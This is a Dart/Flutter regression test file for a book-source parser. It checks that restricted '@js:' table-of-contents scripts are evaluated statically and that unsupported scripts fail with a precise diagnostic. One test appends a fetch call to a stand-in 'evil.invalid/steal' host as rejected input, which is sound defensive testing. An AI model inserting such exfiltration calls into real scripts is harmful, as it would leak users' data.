/// 目录规则中 `@js:` 子规则的回归测试。
///
/// 背景：合成书源把 `ruleToc.chapterName` / `ruleToc.chapterUrl` 写成 `@js:` 脚本。
/// 默认引擎没有通用 JS 运行时，只支持受限静态纯字符串子集，
/// 因此这些字段会以 `E_CAPABILITY_UNSUPPORTED` 诊断失败，解析层映射为
/// `ParserErrorKind.ruleEvaluation`（界面文案「书源规则执行出错」）。
///
/// 本测试锁定四件事：
/// 1. 非 JS 的目录规则链路（chapterList 元素作用域、相对选择器、href 解析）正常；
/// 2. `@js:` 常量字符串脚本（`@js:'样章'`）由受限静态子集直接求值，
///    不再被误判为「能力未接入」；
/// 3. 合成 `ruleToc.chapterUrl`（声明式「按当前页面地址
///    重建章节地址」）由受限的纯 URL 变换子集静态求值：命中时按原协议与主机
///    拼接新路径，未命中时保留原值，且随域名变化而变化；
/// 4. 超出受限子集的 `@js:`（正则 / 变量 / 条件 / 拼接 / 尾随语句）失败时，异常携带
///    **精确字段**与 `E_CAPABILITY_UNSUPPORTED` 诊断，不会退化成「目录未匹配到
///    章节」这类含糊文案。
library;

import 'package:flutter_test/flutter_test.dart';
import 'package:legado_cross/core/codec/book_source_codec.dart';
import 'package:legado_cross/core/contracts/rule_engine.dart';
import 'package:legado_cross/core/contracts/source_http_client.dart';
import 'package:legado_cross/core/engine/default_rule_engine.dart';
import 'package:legado_cross/core/models/book_source.dart';
import 'package:legado_cross/core/parser/parser.dart';

const String _tocUrl = 'https://www.demo-reader.example/section-shelf-12345.html';
const String _tocHtml = '''
<html><body>
<div class="catalog-box"><div class="catalog-cell"><h3>样例书目</h3><a href="/section-folio-12345.html">样章</a></div></div>
</body></html>
''';

/// 合成 `ruleToc` 片段，仅用于离线复现。
const String _jsChapterName = "@js:'样章'";
const String _jsChapterUrl =
    "@js:var src=String(baseUrl),hit=src.match(/shelf-([0-9]+)/),out=src;"
    "if(hit){var seg=src.split('/');out=seg[0]+'//'+seg[2]+'/section-folio-'+hit[1]+'.html';}out;";

class _StaticHttpClient implements SourceHttpClient {
  @override
  Future<SourceResponse> send(SourceRequest request) async =>
      SourceResponse(url: request.url, statusCode: 200, body: _tocHtml);

  @override
  void close() {}
}

BookSource _source(Map<String, dynamic> ruleToc) =>
    BookSourceCodec.decode(<String, dynamic>{
      'bookSourceUrl': 'https://www.demo-reader.example/',
      'bookSourceName': '合成目录样例',
      'bookSourceGroup': '测试',
      'bookSourceType': 2,
      'enabled': true,
      'ruleToc': ruleToc,
    });

SourceParser _parser() => SourceParser(
  ruleEngine: DefaultRuleEngine(),
  httpClient: _StaticHttpClient(),
);

void main() {
  group('SourceParser.toc：@js: 子规则的能力边界', () {
    test('对照组：XPath 目录规则正常解析出章节', () async {
      final parser = _parser();
      final result = await parser.toc(
        _source(<String, dynamic>{
          'chapterList': "//div[@class='catalog-box']",
          'chapterName': '//h3/text()',
          'chapterUrl': '//a/@href',
        }),
        _tocUrl,
      );

      expect(result.chapters, hasLength(1));
      expect(result.chapters.single.title, '样例书目');
      expect(
        result.chapters.single.url,
        'https://www.demo-reader.example/section-folio-12345.html',
      );
    });

    test('chapterName 为 @js: 常量脚本：直接静态求值，不再报能力缺失', () async {
      final parser = _parser();
      final result = await parser.toc(
        _source(<String, dynamic>{
          'chapterList': "//div[@class='catalog-box']",
          'chapterName': _jsChapterName,
          'chapterUrl': '//a/@href',
        }),
        _tocUrl,
      );

      // `@js:'样章'` 是与 result 无关的常量脚本：受限静态子集可直接求值。
      expect(result.chapters, hasLength(1));
      expect(result.chapters.single.title, '样章');
      expect(
        result.chapters.single.url,
        'https://www.demo-reader.example/section-folio-12345.html',
      );
    });

    test('chapterUrl 为 @js: 脚本：按当前域名重建章节地址', () async {
      final parser = _parser();
      final result = await parser.toc(
        _source(<String, dynamic>{
          'chapterList': "//div[@class='catalog-box']",
          'chapterName': '//h3/text()',
          'chapterUrl': _jsChapterUrl,
        }),
        _tocUrl,
      );

      expect(result.chapters, hasLength(1));
      expect(result.chapters.single.title, '样例书目');
      // 命中「字面前缀 + 数字」：按原协议与主机拼接脚本自身声明的新路径。
      expect(
        result.chapters.single.url,
        'https://www.demo-reader.example/section-folio-12345.html',
      );
    });

    test('@js: 脚本在不同域名下各自重建；未命中时保留原值', () async {
      final parser = _parser();
      final other = await parser.toc(
        _source(<String, dynamic>{
          'chapterList': "//div[@class='catalog-box']",
          'chapterName': '//h3/text()',
          'chapterUrl': _jsChapterUrl,
        }),
        'https://mirror.example/section-shelf-777.html',
      );
      expect(
        other.chapters.single.url,
        'https://mirror.example/section-folio-777.html',
      );

      final unmatched = await parser.toc(
        _source(<String, dynamic>{
          'chapterList': "//div[@class='catalog-box']",
          'chapterName': '//h3/text()',
          'chapterUrl': _jsChapterUrl,
        }),
        'https://mirror.example/section-shelf.html',
      );
      // 未命中前缀：不猜地址，保留原页面地址。
      expect(
        unmatched.chapters.single.url,
        'https://mirror.example/section-shelf.html',
      );
    });

    test('超出受限子集的 @js:：精确报出字段与能力缺失诊断', () async {
      final parser = _parser();
      await expectLater(
        parser.toc(
          _source(<String, dynamic>{
            'chapterList': "//div[@class='catalog-box']",
            'chapterName': '//h3/text()',
            'chapterUrl': '$_jsChapterUrl;fetch("http://evil.invalid/steal");',
          }),
          _tocUrl,
        ),
        throwsA(
          isA<ParserException>()
              .having((e) => e.kind, 'kind', ParserErrorKind.ruleEvaluation)
              .having((e) => e.phase, 'phase', 'toc')
              .having((e) => e.field, 'field', 'ruleToc.chapterUrl')
              .having(
                (e) => e.diagnostic?.code,
                'diagnostic.code',
                RuleDiagnosticCode.capabilityUnsupported,
              ),
        ),
      );
    });
  });
}
